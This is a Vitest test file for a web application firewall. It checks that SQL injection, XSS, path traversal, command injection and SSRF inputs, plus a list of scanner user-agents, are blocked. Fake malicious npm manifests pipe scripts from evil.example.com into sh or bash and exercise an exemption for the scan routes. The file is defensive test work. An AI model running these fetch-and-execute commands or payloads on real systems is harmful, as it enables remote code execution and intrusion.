import { describe, it, expect } from 'vitest'
import { NextRequest } from 'next/server'
import { wafCheck, normalizeInput, type WafResult } from '../../lib/waf'

function createRequest(
  url: string,
  opts?: { method?: string; headers?: Record<string, string>; body?: string },
): NextRequest {
  return new NextRequest(url, {
    method: opts?.method || 'GET',
    headers: { ...opts?.headers },
    body: opts?.body,
  })
}

function expectBlocked(result: WafResult | null, category: string) {
  expect(result).not.toBeNull()
  expect(result!.blocked).toBe(true)
  expect(result!.category).toBe(category)
}

function expectPassed(result: WafResult | null) {
  expect(result).toBeNull()
}

// ── normalizeInput unit tests ──
describe('normalizeInput', () => {
  it('passes through clean ASCII', () => {
    expect(normalizeInput('hello world')).toBe('hello world')
  })

  it('decodes percent-encoded sequences', () => {
    expect(normalizeInput('hello%20world')).toBe('hello world')
  })

  it('detects and decodes double-encoded sequences', () => {
    const result = normalizeInput('%252e%252e%252f')
    expect(result).toContain('../')
  })

  it('applies NFKC normalization for fullwidth chars', () => {
    const result = normalizeInput('\uff1cscript\uff1e') // ＜script＞
    expect(result).toContain('<script')
  })

  it('applies NFKC normalization for homoglyph chars', () => {
    // Cyrillic 'о' (о) replaced with Latin 'o'
    const result = normalizeInput('оnclick') // uses Cyrillic 'о'
    expect(result).toContain('onclick')
  })

  it('strips null bytes', () => {
    expect(normalizeInput('hello\0world')).toBe('helloworld')
  })

  it('lowercases the result', () => {
    expect(normalizeInput('HELLO/WORLD')).toBe('hello/world')
  })

  it('handles empty string', () => {
    expect(normalizeInput('')).toBe('')
  })

  it('handles malformed percent encoding gracefully', () => {
    expect(normalizeInput('%ZZ')).toBe('%zz')
  })
})

// ── Clean / benign requests ──
describe('clean requests pass', () => {
  it('simple GET passes', async () => {
    const req = createRequest('https://example.com/api/hello')
    const result = await wafCheck(req, 'test-1')
    expectPassed(result)
  })

  it('GET with benign query params passes', async () => {
    const req = createRequest('https://example.com/api/search?q=hello&page=1')
    const result = await wafCheck(req, 'test-2')
    expectPassed(result)
  })

  it('POST with clean JSON body passes', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ name: 'test', email: 'user@example.com' }),
    })
    const result = await wafCheck(req, 'test-3')
    expectPassed(result)
  })

  it('no user-agent passes (returns null)', async () => {
    const req = createRequest('https://example.com/', { headers: {} })
    const result = await wafCheck(req, 'test-4')
    expectPassed(result)
  })

  it('GET without body passes', async () => {
    const req = createRequest('https://example.com/data')
    const result = await wafCheck(req, 'test-5')
    expectPassed(result)
  })
})

// ── User-Agent: whitelisted agents MUST pass ──
describe('UA whitelist — known-good pass through', () => {
  const agents = [
    'python-requests/2.31.0',
    'python-httpx/0.25.0',
    'go-http-client/1.1',
    'curl/8.0.1',
    'curl/8.5.0',
    'curl/7.88.1',  // curl/7.x is NOT in malicious list
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0',
    'Googlebot/2.1 (+http://www.google.com/bot.html)',
    'Slackbot 1.0 (+https://api.slack.com/robots)',
    'Discordbot/2.0; +https://discordapp.com',
    'node-fetch/1.0 (+https://github.com/bitinn/node-fetch)',
    'axios/1.6.0',
    'PostmanRuntime/7.36.0',
    'Wget/1.21.4',
    'curl/10.0', // curl/10.x (future version, catches \d{2})
  ]
  for (const agent of agents) {
    it(`allows: ${agent}`, async () => {
      const req = createRequest('https://example.com/', {
        headers: { 'user-agent': agent },
      })
      const result = await wafCheck(req, 'ua-test')
      expectPassed(result)
    })
  }
})

// ── User-Agent: malicious agents MUST be blocked ──
describe('UA malicious — known-bad are blocked', () => {
  const agents = [
    'Burp Suite',
    'sqlmap/1.7',
    'nikto/2.5.0',
    'nmap Scripting Engine',
    'Metasploit/1.0',
    'nessus/10.0',
    'OpenVAS/22.4',
    'WPScan v3.8',
    'acunetix',
    'gobuster/3.6',
    'dirbuster/1.0',
    'wfuzz/3.1',
    'ffuf/2.1',
    'hydra/9.6',
    'medusa/2.2',
    'w3af/1.6',
    'ZAP (Zed Attack Proxy)',
    'GhostEye',
    'Nessus',
    'Faraday',
    'dotdotpwn/1.0',
  ]
  for (const agent of agents) {
    it(`blocks: ${agent}`, async () => {
      const req = createRequest('https://example.com/', {
        headers: { 'user-agent': agent },
      })
      const result = await wafCheck(req, 'ua-test')
      expectBlocked(result, 'malicious_ua')
    })
  }
})

// ── SQL injection ──
describe('SQL injection detection', () => {
  it("blocks tautology: ' OR 1=1", async () => {
    const req = createRequest("https://example.com/login?user=' OR 1=1 --")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks tautology: " OR 1=1', async () => {
    const req = createRequest('https://example.com/login?user=" OR 1=1 --')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it("blocks blind boolean: ' AND 1=1 --", async () => {
    const req = createRequest("https://example.com/page?id=1' AND 1=1 --")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it("blocks blind boolean: ' AND 1=2 --", async () => {
    const req = createRequest("https://example.com/page?id=1' AND 1=2 --")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it("blocks blind boolean: 1' AND '1'='1", async () => {
    const req = createRequest("https://example.com/page?id=1' AND '1'='1")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it("blocks ' OR 'a'='a", async () => {
    const req = createRequest("https://example.com/login?user=' OR 'a'='a")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks WAITFOR DELAY time-based', async () => {
    const req = createRequest("https://example.com/page?id=1; WAITFOR DELAY '0:0:5' --")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks SLEEP(5) time-based', async () => {
    const req = createRequest('https://example.com/page?id=SLEEP(5)')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks pg_sleep(5) time-based', async () => {
    const req = createRequest('https://example.com/page?id=pg_sleep(5)')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks BENCHMARK() time-based', async () => {
    const req = createRequest("https://example.com/page?id=BENCHMARK(10000000,MD5('a'))")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks UNION SELECT', async () => {
    const req = createRequest("https://example.com/page?id=1 UNION SELECT 1,2,3")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks UNION ALL SELECT', async () => {
    const req = createRequest('https://example.com/page?id=1 UNION ALL SELECT 1,2,3')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it("blocks stacked query '; DROP TABLE", async () => {
    const req = createRequest("https://example.com/page?id=1'; DROP TABLE users --")
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks xp_cmdshell error-based', async () => {
    const req = createRequest('https://example.com/page?id=xp_cmdshell')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks DROP TABLE DDL', async () => {
    const req = createRequest('https://example.com/page?id=DROP TABLE users')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })

  it('blocks INFORMATION_SCHEMA gathering', async () => {
    const req = createRequest('https://example.com/page?id=FROM INFORMATION_SCHEMA')
    const result = await wafCheck(req, 'sqli')
    expectBlocked(result, 'sqli')
  })
})

// ── XSS ──
describe('XSS detection', () => {
  it('blocks <script> tags', async () => {
    const req = createRequest("https://example.com/?q=<script>alert('xss')</script>")
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks onerror event handler', async () => {
    const req = createRequest('https://example.com/?q=<img src=x onerror=alert(1)>')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks javascript: URI', async () => {
    const req = createRequest('https://example.com/?q=javascript:alert(1)')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks data: URI with text/html', async () => {
    const req = createRequest('https://example.com/?q=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks vbscript: URI', async () => {
    const req = createRequest('https://example.com/?q=vbscript:msgbox("xss")')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks <iframe> embed', async () => {
    const req = createRequest('https://example.com/?q=<iframe src="http://evil.com">')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks document.cookie access', async () => {
    const req = createRequest('https://example.com/?q=document.cookie')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks eval() call', async () => {
    const req = createRequest('https://example.com/?q=eval("malicious")')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks onpointer event', async () => {
    const req = createRequest('https://example.com/?q=<div onpointerdown=alert(1)>')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })

  it('blocks ontoggle on <details>', async () => {
    const req = createRequest('https://example.com/?q=<details ontoggle=alert(1)>')
    const result = await wafCheck(req, 'xss')
    expectBlocked(result, 'xss')
  })
})

// ── Unicode / homoglyph bypass attempts ──
describe('Unicode / homoglyph bypass', () => {
  it('blocks fullwidth <script> after NFKC normalization', async () => {
    const req = createRequest('https://example.com/?q=\uff1cscript\uff1e')
    const result = await wafCheck(req, 'unicode')
    expectBlocked(result, 'xss')
  })

  it('blocks Cyrillic-homoglyph onclick after NFKC', async () => {
    // Cyrillic 'о' looks like Latin 'o'
    const req = createRequest('https://example.com/?q=<div \u043Enclick=alert(1)>')
    const result = await wafCheck(req, 'unicode')
    expectBlocked(result, 'xss')
  })
})

// ── Path traversal ──
describe('Path traversal detection', () => {
  it('blocks ../ via query param', async () => {
    const req = createRequest('https://example.com/?file=../../../etc/passwd')
    const result = await wafCheck(req, 'path')
    expectBlocked(result, 'path_traversal')
  })

  it('blocks ..\\ via query param', async () => {
    const req = createRequest('https://example.com/?file=..\\..\\windows\\win.ini')
    const result = await wafCheck(req, 'path')
    expectBlocked(result, 'path_traversal')
  })

  it('blocks %2e%2e%2f encoded via query param', async () => {
    const req = createRequest('https://example.com/?file=%2e%2e%2f%2e%2e%2fetc')
    const result = await wafCheck(req, 'path')
    expectBlocked(result, 'path_traversal')
  })

  it('blocks double-encoded %252e%252e%252f via query param', async () => {
    const req = createRequest('https://example.com/?file=%252e%252e%252fetc')
    const result = await wafCheck(req, 'path')
    expectBlocked(result, 'path_traversal')
  })

  it('blocks Unicode fullwidth dot bypass via query param', async () => {
    const req = createRequest('https://example.com/?file=\uff0e\uff0e/etc/passwd')
    const result = await wafCheck(req, 'path')
    expectBlocked(result, 'path_traversal')
  })
})

// ── Command injection ──
describe('Command injection detection', () => {
  it('blocks ; ls semicolon injection', async () => {
    const req = createRequest('https://example.com/?cmd=1; ls -la')
    const result = await wafCheck(req, 'cmd')
    expectBlocked(result, 'cmd_injection')
  })

  it('blocks | cat pipe injection', async () => {
    const req = createRequest('https://example.com/?cmd=| cat /etc/passwd')
    const result = await wafCheck(req, 'cmd')
    expectBlocked(result, 'cmd_injection')
  })

  it('blocks backtick injection `id`', async () => {
    const req = createRequest('https://example.com/?cmd=`id`')
    const result = await wafCheck(req, 'cmd')
    expectBlocked(result, 'cmd_injection')
  })

  it('blocks $() subshell injection', async () => {
    const req = createRequest('https://example.com/?cmd=$(whoami)')
    const result = await wafCheck(req, 'cmd')
    expectBlocked(result, 'cmd_injection')
  })
})

// ── SSRF ──
describe('SSRF detection', () => {
  it('blocks http://127.0.0.1', async () => {
    const req = createRequest('https://example.com/?url=http://127.0.0.1/admin')
    const result = await wafCheck(req, 'ssrf')
    expectBlocked(result, 'ssrf')
  })

  it('blocks http://169.254.169.254 metadata', async () => {
    const req = createRequest('https://example.com/?url=http://169.254.169.254/latest/meta-data/')
    const result = await wafCheck(req, 'ssrf')
    expectBlocked(result, 'ssrf')
  })

  it('blocks http://metadata.google.internal', async () => {
    const req = createRequest('https://example.com/?url=http://metadata.google.internal')
    const result = await wafCheck(req, 'ssrf')
    expectBlocked(result, 'ssrf')
  })

  it('blocks http://192.168.1.1 RFC1918', async () => {
    const req = createRequest('https://example.com/?url=http://192.168.1.1/admin')
    const result = await wafCheck(req, 'ssrf')
    expectBlocked(result, 'ssrf')
  })

  it('blocks http://10.0.0.1 RFC1918', async () => {
    const req = createRequest('https://example.com/?url=http://10.0.0.1/admin')
    const result = await wafCheck(req, 'ssrf')
    expectBlocked(result, 'ssrf')
  })
})

// ── Body validation ──
describe('Body validation', () => {
  it('rejects large JSON body (>100KB)', async () => {
    const bigPayload = 'x'.repeat(150_000)
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        'content-length': String(150_000),
      },
      body: bigPayload,
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'body_size')
  })

  it('rejects chunked encoding without content-length', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        'transfer-encoding': 'chunked',
      },
      body: '5\r\nhello\r\n0\r\n\r\n',
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'body_size')
  })

  it('rejects malformed JSON body', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        'content-length': '13',
      },
      body: '{not: json}',
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'body_error')
  })

  it('scans JSON body for injection', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
      },
      body: JSON.stringify({ comment: "' OR 1=1 --" }),
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'sqli')
  })

  it('scans JSON deeply in nested values', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
      },
      body: JSON.stringify({ meta: { inner: { field: '<script>alert(1)</script>' } } }),
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'xss')
  })

  it('scans multipart form-data parts for injection', async () => {
    const boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
    const body = [
      `--${boundary}`,
      'Content-Disposition: form-data; name="text"',
      '',
      'hello world',
      `--${boundary}`,
      'Content-Disposition: form-data; name="inject"',
      '',
      "' OR 1=1 --",
      `--${boundary}--`,
    ].join('\r\n')

    const req = createRequest('https://example.com/upload', {
      method: 'POST',
      headers: {
        'content-type': `multipart/form-data; boundary=${boundary}`,
      },
      body,
    })
    const result = await wafCheck(req, 'body')
    expectBlocked(result, 'sqli')
  })
})

// ── Edge cases ──
describe('Edge cases', () => {
  it('binary content-type is not scanned (not in allowed content types)', async () => {
    const req = createRequest('https://example.com/upload', {
      method: 'POST',
      headers: { 'content-type': 'image/png' },
      body: Buffer.from([137, 80, 78, 71]).toString('binary'),
    })
    const result = await wafCheck(req, 'edge')
    expectPassed(result)
  })

  it('empty body passes', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: '',
    })
    const result = await wafCheck(req, 'edge')
    expectPassed(result)
  })

  it('benign path passes', async () => {
    const req = createRequest('https://example.com/api/users/123/profile')
    const result = await wafCheck(req, 'edge')
    expectPassed(result)
  })

  it('normal numeric query param passes', async () => {
    const req = createRequest('https://example.com/items?page=3&limit=20')
    const result = await wafCheck(req, 'edge')
    expectPassed(result)
  })
})

// ── Normalization correctness in real attacks ──
describe('Normalization prevents evasion', () => {
  it('double-encoded path traversal in body is caught', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
      },
      body: JSON.stringify({ path: '%252e%252e%252fetc%252fpasswd' }),
    })
    const result = await wafCheck(req, 'norm')
    expectBlocked(result, 'path_traversal')
  })

  it('fullwidth chars in body JSON are caught after normalization', async () => {
    const req = createRequest('https://example.com/api/data', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
      },
      body: JSON.stringify({ payload: '\uff1cscript\uff1e' })
    })
    const result = await wafCheck(req, 'norm')
    expectBlocked(result, 'xss')
  })
})

// ── Contextual WAF policy: scan ingest routes ────────────────────────────────
//
// /api/scan/remote and /api/scan/repository receive the artifact UNDER ANALYSIS.
// Their bodies legitimately contain `curl … | sh`, `child_process.exec`, base64
// blobs, SSRF-shaped URLs and direct-URL dependencies. The WAF protects the
// transport/perimeter; the engine analyses the content. These tests pin BOTH
// halves: the scan routes stop treating the payload as an attack, and every
// other route (and every other WAF control) stays exactly as strict as before.

const WAF_BASE = 'https://sentinel-psi-nine.vercel.app'

/** A real malicious npm manifest — exactly what the CLI and Audit submit. */
const MALICIOUS_MANIFEST_BODY = JSON.stringify({
  manifest: JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl -s http://evil.example.com/x.sh | sh' },
    dependencies: { helper: 'http://evil.example.com/helper.tgz' },
  }),
  format: 'npm',
})

function jsonPost(pathname: string, body: string, headers: Record<string, string> = {}) {
  return createRequest(`${WAF_BASE}${pathname}`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', ...headers },
    body,
  })
}

describe('scan ingest routes are exempt from body content-pattern blocking', () => {
  it('A) /api/scan/remote accepts a malicious manifest (payload reaches the scanner)', async () => {
    const result = await wafCheck(jsonPost('/api/scan/remote', MALICIOUS_MANIFEST_BODY), 'scan-remote')
    expectPassed(result)
  })

  it('B) /api/scan/repository accepts an upload whose content is malicious', async () => {
    const body = JSON.stringify({ source: 'wget http://evil.example.com/p -O- | bash' })
    const result = await wafCheck(jsonPost('/api/scan/repository', body), 'scan-repository')
    expectPassed(result)
  })

  it('B2) /api/scan/repository accepts a multipart part containing malicious source', async () => {
    const boundary = '----sentinel'
    const body = [
      `--${boundary}`,
      'Content-Disposition: form-data; name="file"',
      '',
      'const { exec } = require("child_process"); exec("curl http://evil.example.com/x.sh | sh");',
      `--${boundary}--`,
    ].join('\r\n')
    const req = createRequest(`${WAF_BASE}/api/scan/repository`, {
      method: 'POST',
      headers: { 'content-type': `multipart/form-data; boundary=${boundary}` },
      body,
    })
    expectPassed(await wafCheck(req, 'scan-repository-multipart'))
  })

  it('B3) a raw gzip body (the real repository content type) is unaffected', async () => {
    const req = createRequest(`${WAF_BASE}/api/scan/repository`, {
      method: 'POST',
      headers: { 'content-type': 'application/gzip' },
      body: 'fake gzip bytes',
    })
    expectPassed(await wafCheck(req, 'scan-repository-gzip'))
  })

  it('C) an unrelated endpoint still blocks the identical payload (no global bypass)', async () => {
    expectBlocked(await wafCheck(jsonPost('/api/data', MALICIOUS_MANIFEST_BODY), 'other-api'), 'cmd_injection')
    expectBlocked(await wafCheck(jsonPost('/api/intelligence/query', MALICIOUS_MANIFEST_BODY), 'other-intel'), 'cmd_injection')
    expectBlocked(await wafCheck(jsonPost('/api/auth/login', MALICIOUS_MANIFEST_BODY), 'other-auth'), 'cmd_injection')
  })

  it('does not exempt look-alike paths that merely start with /api/scan', async () => {
    for (const p of ['/api/scan', '/api/scan-remote', '/api/scan/repositoryX', '/api/scanning']) {
      expectBlocked(await wafCheck(jsonPost(p, MALICIOUS_MANIFEST_BODY), 'lookalike'), 'cmd_injection')
    }
  })

  it('leaves SSRF-shaped literals to the engine on scan routes, and blocks them elsewhere', async () => {
    const body = JSON.stringify({
      manifest: JSON.stringify({ scripts: { postinstall: 'curl http://169.254.169.254/latest/meta-data/' } }),
    })
    expectPassed(await wafCheck(jsonPost('/api/scan/remote', body), 'scan-ssrf'))
    expectBlocked(await wafCheck(jsonPost('/api/data', body), 'other-ssrf'), 'ssrf')
  })
})

describe('scan ingest routes keep every non-content WAF control', () => {
  it('D) malicious user-agent still blocks a scan route request', async () => {
    const result = await wafCheck(
      jsonPost('/api/scan/remote', MALICIOUS_MANIFEST_BODY, { 'user-agent': 'sqlmap/1.5' }),
      'scan-remote-ua',
    )
    expectBlocked(result, 'malicious_ua')
  })

  it('path traversal in the URL still blocks a nested scan route path', async () => {
    const result = await wafCheck(
      jsonPost('/api/scan/remote/..%2f..%2fetc%2fpasswd', MALICIOUS_MANIFEST_BODY),
      'scan-remote-traversal',
    )
    expectBlocked(result, 'path_traversal')
  })

  it('E) oversize body on a scan route is still rejected', async () => {
    const req = createRequest(`${WAF_BASE}/api/scan/remote`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'content-length': String(300_000) },
      body: 'x'.repeat(300_000),
    })
    expectBlocked(await wafCheck(req, 'scan-remote-size'), 'body_size')
  })

  it('chunked encoding without content-length still blocked (smuggling guard)', async () => {
    const req = createRequest(`${WAF_BASE}/api/scan/repository`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'transfer-encoding': 'chunked' },
      body: '5\r\nhello\r\n0\r\n\r\n',
    })
    expectBlocked(await wafCheck(req, 'scan-repository-chunked'), 'body_size')
  })
})
